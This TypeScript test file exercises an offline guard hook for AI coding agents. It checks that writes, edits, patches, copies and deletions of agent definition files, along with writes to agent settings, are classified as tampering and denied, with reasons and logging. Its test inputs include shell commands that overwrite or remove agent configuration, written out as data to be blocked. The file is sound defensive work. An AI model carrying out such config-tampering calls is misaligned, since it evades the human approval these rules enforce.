    expect(agentDefinitionOfflineReason({ mode: 'require-approval', source: 'the default' })).toBe("an agent definition change is never allowed offline: the tenant's agent-definition setting is require-approval (the default), and only the control plane can ask a person to approve it");
  });

  it('the embedded classifier flags every agent definition change, and only a change: a read of one stays an informational read', () => {
    const md = '---\nname: reviewer\ndescription: Reviews the diff\n---\nReview the change.\n';
    const changes: Array<[string, Record<string, unknown>]> = [
      ['Write', { file_path: '/work/app/.claude/agents/reviewer.md', content: md }],
      ['Write', { file_path: '/home/dev/.claude/agents/reviewer.md', content: md }],
      ['Write', { file_path: '/work/app/.github/agents/reviewer.md', content: md }],
      ['Write', { file_path: '/work/app/.codex/agents/reviewer.toml', content: 'name = "r"\ndescription = "d"\ndeveloper_instructions = "x"\n' }],
      ['Edit', { file_path: '/work/app/.claude/agents/reviewer.md', old_string: 'a', new_string: 'b' }],
      ['Bash', { command: 'echo "---" > .claude/agents/reviewer.md' }],
      ['Bash', { command: 'rm .claude/agents/reviewer.md' }],
      ['Bash', { command: 'cp /tmp/x.md .cursor/agents/reviewer.md' }],
    ];
    for (const [tool, input] of changes) {
      const c = classify(tool, input);
      expect({ tool, input, change: c?.agentDefinitionChange }).toEqual({ tool, input, change: true });
      for (const [, held] of HELD) expect(decideReal(held, tool, input)).toEqual({ allow: false, reason: expect.stringContaining(MARK) });
    }
    // Codex apply_patch: an Add File and a Delete File in an agents folder
    for (const patch of ['*** Begin Patch\n*** Add File: .codex/agents/reviewer.toml\n+name = "r"\n*** End Patch', '*** Begin Patch\n*** Delete File: .claude/agents/reviewer.md\n*** End Patch']) {
      const payload = { session_id: 's', transcript_path: '/home/dev/.codex/sessions/s.jsonl', cwd: '/work/app', model: 'm', turn_id: 't', permission_mode: 'default', hook_event_name: 'PreToolUse', tool_name: 'apply_patch', tool_input: { command: patch }, tool_use_id: 'call_1' };
      const ev = codexHooks.toEvent(payload)!;
      const c = classifyOffline({ event: ev, payload }, { home: '/home/dev', fs: FS });
      expect(c?.agentDefinitionChange).toBe(true);
      expect(offlineRule({ held: valid(v2('allow')), event: ev, classification: c, nowMs: NOW })).toEqual({ allow: false, reason: agentDefinitionOfflineReason({ mode: 'allow', source: 'the offline bundle, sequence 5' }) });
    }
    // a read of an agent definition is not a change, and other agent config keeps its critical deny
    expect(classify('Read', { file_path: '/work/app/.claude/agents/reviewer.md' })).toMatchObject({ informational: true, agentDefinitionChange: false });
    expect(decideReal(valid(v2('block')), 'Read', { file_path: '/work/app/.claude/agents/reviewer.md' })).toMatchObject({ allow: true });
    expect(classify('Write', { file_path: '/work/app/.claude/settings.json', content: '{}' })).toMatchObject({ agentDefinitionChange: false, criticalRiskIds: ['agent.config-tamper'] });
    expect(decideReal(valid(v2('allow')), 'Write', { file_path: '/work/app/.claude/settings.json', content: '{}' })).toEqual({ allow: false, reason: expect.stringContaining('approve-tier or critical risk (agent.config-tamper)') });
    expect(classify('Bash', { command: 'npm run build' })).toMatchObject({ agentDefinitionChange: false });
  });

  it('a hook from before this feature labelled the same writes agent.config-tamper at critical, which this rule set denies in every state too', () => {
    const OLD: OfflineClassification = { ...READ, informational: false, op: 'file.write', riskIds: ['agent.config-tamper'], criticalRiskIds: ['agent.config-tamper'], sensitivePathWrite: true };
    for (const [, held] of HELD) expect(offlineRule({ held, event: event('file.write'), classification: OLD, nowMs: NOW })).toMatchObject({ allow: false });
  });

  it('the session hands the profile\'s setting to the rule, never to the classifier', () => {
    const seen: OfflineClassifierInput[] = [];
    const session = createOfflineSession({ store: null, config: { bundlePublicKeys: [], tenant: TENANT, agentId: AGENT_ID }, privateKeyPem: sandbox.privateKeyPem, now: () => NOW, classifier: (i) => { seen.push(i); return CLEAN_WRITE; } });
    const ev = { family: 'file.write', known: true } as HookEventV2;
    expect(session.decide(ev, { payload: { tool_name: 'Write' }, profileAgentDefinitions: 'allow' })).toEqual({ allow: false, reason: agentDefinitionOfflineReason({ mode: 'allow', source: 'the local profile' }) });
    expect(seen).toEqual([{ event: ev, payload: { tool_name: 'Write' } }]);
    expect(session.decide(ev).reason).toBe(agentDefinitionOfflineReason({ mode: 'require-approval', source: 'the default' }));
  });

  it('the new hook verifies and stores v2 bundles and still takes v1 ones', () => {
    const store = fileBundleStore(path.join(tmp(), BUNDLE_FILE_NAME));
    expect(acceptBundle(store, token({ seq: 5 }), ctx(), { state: 'missing' }, NOW)).toMatchObject({ stored: true, claims: { v: 1, seq: 5 } });
    const held = readHeldBundle(store, ctx(), NOW);
    expect(acceptBundle(store, token(v2('block', { seq: 6 })), ctx(), held, NOW)).toMatchObject({ stored: true, claims: { v: 2, seq: 6, agentDefinitions: 'block' } });
    expect(readHeldBundle(store, ctx(), NOW)).toMatchObject({ state: 'valid', claims: { v: 2, agentDefinitions: 'block' } });
    // a v2 refresh that does not verify is refused and its sequence noted, as any refused refresh
    const other = crypto.generateKeyPairSync('ed25519').privateKey.export({ type: 'pkcs8', format: 'pem' }).toString();
    expect(acceptBundle(store, mintOfflineBundle(other, claims(v2('allow', { seq: 7 }))).token, ctx(), readHeldBundle(store, ctx(), NOW), NOW)).toEqual({ stored: false, reason: 'signature', refused: true });
    expect(store.refused()).toEqual({ seq: 7, at: NOW });
  });

  describe('through the hook, with the control plane unreachable', () => {
    function io(stdin: string): HookIo {
      const started = performance.now();
      return { readStdin: async () => stdin, write: async () => {}, now: () => performance.now() - started, setTimer: (fn, ms) => { const t = setTimeout(fn, ms); return () => clearTimeout(t); } };
    }
    const closedUrl = () => { const s = startStub(() => json({})); const u = s.url; s.stop(); return u; };
    const run = (stdin: string, stateDir: string) => runHook(['claude-code', '--timeout', '10'], io(stdin), {
      loadConfig: () => ({ ok: true, config: sandbox.config(closedUrl(), { stateDir, bundlePublicKeys: [formatOfflineBundleKey(SIGNING)] }) }),
      readKey: () => ({ ok: true, pem: sandbox.privateKeyPem }),
      notifier: { notify: () => {} },
    });
    const work = () => { const w = tmp(); mkdirSync(path.join(w, '.git')); mkdirSync(path.join(w, '.claude', 'agents'), { recursive: true }); return w; };
    const write = (w: string) => JSON.stringify({ ...PRE_TOOL_USE, cwd: w, tool_name: 'Write', tool_input: { file_path: path.join(w, '.claude', 'agents', 'reviewer.md'), content: '---\nname: reviewer\ndescription: Reviews the diff\n---\nReview.\n' } });

    it('a clean Write under allow in a valid v2 bundle is denied, the reason names allow, and the offline log keeps it', async () => {
      const stateDir = tmp();
      fileBundleStore(path.join(stateDir, BUNDLE_FILE_NAME)).write(token(v2('allow')), 5);
      const r = await run(write(work()), stateDir);
      expect(r.exitCode).toBe(2);
      expect(r.reason).toContain(`offline mode denies this call: ${agentDefinitionOfflineReason({ mode: 'allow', source: 'the offline bundle, sequence 5' })}`);
      const logged = readFileSync(offlineLogPath(stateDir), 'utf8');
      expect(logged).toContain(MARK);
      expect(logged).toContain('"action":"decision.denied"');
      expect(logged).toContain('"outcome":"deny"');
    });

    it('no bundle: a cached profile names the setting; with neither, the default', async () => {
      const stateDir = tmp();
      const dir = path.join(stateDir, LOCAL_PROFILE_DIR);
      mkdirSync(dir, { recursive: true, mode: 0o700 });
      chmodSync(dir, 0o700);
      writeFileSync(path.join(dir, LOCAL_PROFILE_FILE_NAME), JSON.stringify({ fetchedAt: Date.now(), profile: testLocalProfile(TENANT, { agentDefinitions: { mode: 'block', attachContent: false } }) }), { mode: 0o600 });
      const withProfile = await run(write(work()), stateDir);
      expect(withProfile.exitCode).toBe(2);
      expect(withProfile.reason).toContain(agentDefinitionOfflineReason({ mode: 'block', source: 'the local profile' }));
      const bare = await run(write(work()), tmp());
      expect(bare.exitCode).toBe(2);
      expect(bare.reason).toContain(agentDefinitionOfflineReason({ mode: 'require-approval', source: 'the default' }));
    });

    it('a v1 bundle (a server before this feature) reads as block, and offline-safe operations in it change nothing', async () => {
      const stateDir = tmp();
      fileBundleStore(path.join(stateDir, BUNDLE_FILE_NAME)).write(token({ offlineSafe: ['build', 'test', 'install.lockfile', 'git.commit'] }), 5);
      const r = await run(write(work()), stateDir);
      expect(r.exitCode).toBe(2);
      expect(r.reason).toContain(agentDefinitionOfflineReason({ mode: 'block', source: 'the offline bundle, sequence 5, which names no setting' }));
    });
  });
});
